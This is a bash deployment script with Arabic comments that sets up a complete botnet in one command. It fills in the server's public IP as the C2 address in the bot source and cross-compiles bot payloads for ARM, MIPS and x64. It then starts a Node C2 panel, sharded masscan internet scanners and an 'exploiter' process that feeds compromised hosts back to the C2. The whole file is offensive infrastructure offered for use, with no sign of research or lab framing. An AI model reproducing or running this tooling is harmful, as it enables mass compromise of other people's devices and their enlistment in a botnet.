#!/bin/bash
# تثبيت وتشغيل تلقائي بالكامل — أمر واحد.
#   bash deploy.sh auto              -> يكتشف IP العام ويولّد PSK وتوكن عشوائيين
#   bash deploy.sh 203.0.113.7       -> IP صريح، توكن عشوائي
#   bash deploy.sh 203.0.113.7 TOK   -> كل شيء صريح
set -uo pipefail
cd "$(dirname "$0")" || exit 1

log(){ printf '\033[1;32m==>\033[0m %s\n' "$*"; }
die(){ printf '\033[1;31m[x]\033[0m %s\n' "$*" >&2; exit 1; }

PUB="${1:-}"
[ -z "$PUB" ] && die "bash deploy.sh <PUB_IP|auto> [API_TOKEN] [PSK]"
[ "$(id -u)" = "0" ] || die "شغّله كـ root (sudo bash deploy.sh …)"

if [ "$PUB" = "auto" ]; then
  PUB="$(curl -4 -s --max-time 6 https://api.ipify.org || true)"
  [ -z "$PUB" ] && PUB="$(ip -4 route get 1.1.1.1 2>/dev/null | sed -n 's/.*src \([0-9.]*\).*/\1/p')"
  [ -z "$PUB" ] && die "تعذّر اكتشاف IP العام، مرّره صريحًا"
fi
echo "$PUB" | grep -qE '^[0-9.]+$' || die "IP غير صالح: $PUB"
API="${2:-$(head -c12 /dev/urandom | od -An -tx1 | tr -d ' \n')}"
PSK="${3:-}"

log "الهدف $PUB"

# ── 1) الحزم ──
export DEBIAN_FRONTEND=noninteractive
if command -v apt-get >/dev/null; then
  log "تثبيت الحزم (قد يأخذ دقائق)"
  apt-get update -qq >/dev/null 2>&1 || true
  apt-get install -y -qq nodejs npm masscan build-essential python3 python3-pip \
      curl ca-certificates gcc-arm-linux-gnueabi gcc-aarch64-linux-gnu \
      gcc-mips-linux-gnu gcc-mipsel-linux-gnu gcc-mips64-linux-gnuabi64 >/dev/null 2>&1 \
    || log "بعض الحزم فشلت — أكمل بالمعماريات المتوفرة"
else
  log "لا apt-get: تأكد يدويًا من node/npm/masscan/gcc و cross-compilers"
fi
command -v node >/dev/null || die "node غير مثبت"
command -v python3 >/dev/null || die "python3 غير مثبت"
python3 -c 'import aiohttp' 2>/dev/null || pip install --quiet aiohttp \
  || pip install --quiet --break-system-packages aiohttp \
  || die "تعذّر تثبيت aiohttp"
command -v masscan >/dev/null || log "تحذير: masscan مفقود — الماسح لن يعمل"

# ── 2) PSK + العناوين ──
log "توليد/حقن PSK"
if [ -n "$PSK" ]; then python3 tools/inject_psk.py "$PSK"; else python3 tools/inject_psk.py; fi || die "فشل حقن PSK"

log "ضبط عناوين C2 في bot.c و scan/common.py"
cp -n bot/bot.c bot/bot.c.orig 2>/dev/null || true
sed -i "s/C2_IP_1/$PUB/g; s/C2_IP_2/$PUB/g" bot/bot.c
sed -i "s#http://127.0.0.1:5000#http://$PUB:5000#g" scan/common.py

# ── 3) بناء + اختبار إلزامي ──
log "اختبار التشفير (إلزامي)"
(cd bot && make test) || die "اختبار crypto فشل — لا تنشر هكذا"
rm -f /tmp/ct

log "بناء الثنائيات"
mkdir -p c2/payloads
(cd bot && make bots so) 2>&1 | tail -20
ls -1 c2/payloads | tr '\n' ' '; echo
[ -s c2/payloads/x64 ] || die "لم يُبنَ حتى x64 — راجع أخطاء gcc"

# ── 4) التبعيات ──
log "تثبيت حزم node"
(cd c2 && npm install --silent --no-audit --no-fund) || die "npm install فشل"

# ── 5) موارد ──
sysctl -w fs.file-max=1048576 >/dev/null 2>&1 || true
ulimit -n 1048576 2>/dev/null || true
bash stop.sh >/dev/null 2>&1 || true

# ── 6) تشغيل ──
log "تشغيل C2"
(cd c2 && DB=./v4.db API_TOKEN="$API" PUB_IP="$PUB" nohup node server.js > ../c2.log 2>&1 & echo $! > ../c2.pid)
sleep 3
kill -0 "$(cat c2.pid)" 2>/dev/null || { tail -30 c2.log; die "السيرفر لم يشتغل — راجع c2.log"; }

if command -v masscan >/dev/null; then
  log "تشغيل الماسح بشطرين"
  (cd scan && C2="http://127.0.0.1:5000" PUB="http://$PUB:5000" API_TOKEN="$API" SHARD=1/2 \
    nohup python3 -m scan.scanner > ../scan1.log 2>&1 & echo $! > ../scan1.pid)
  (cd scan && C2="http://127.0.0.1:5000" PUB="http://$PUB:5000" API_TOKEN="$API" SHARD=2/2 \
    nohup python3 -m scan.scanner > ../scan2.log 2>&1 & echo $! > ../scan2.pid)
else
  log "تخطّي الماسح (لا masscan) — يمكن الإدخال يدويًا عبر /api/ingest"
fi

log "تشغيل المُستغِل"
(cd scan && C2="http://127.0.0.1:5000" PUB="http://$PUB:5000" API_TOKEN="$API" \
  nohup python3 -m scan.exploiter > ../exp.log 2>&1 & echo $! > ../exp.pid)

echo
echo "اللوحة : http://$PUB:5000   (x-token = $API)"
echo "السجلّات : tail -f c2.log exp.log"
echo "الإيقاف : bash stop.sh"
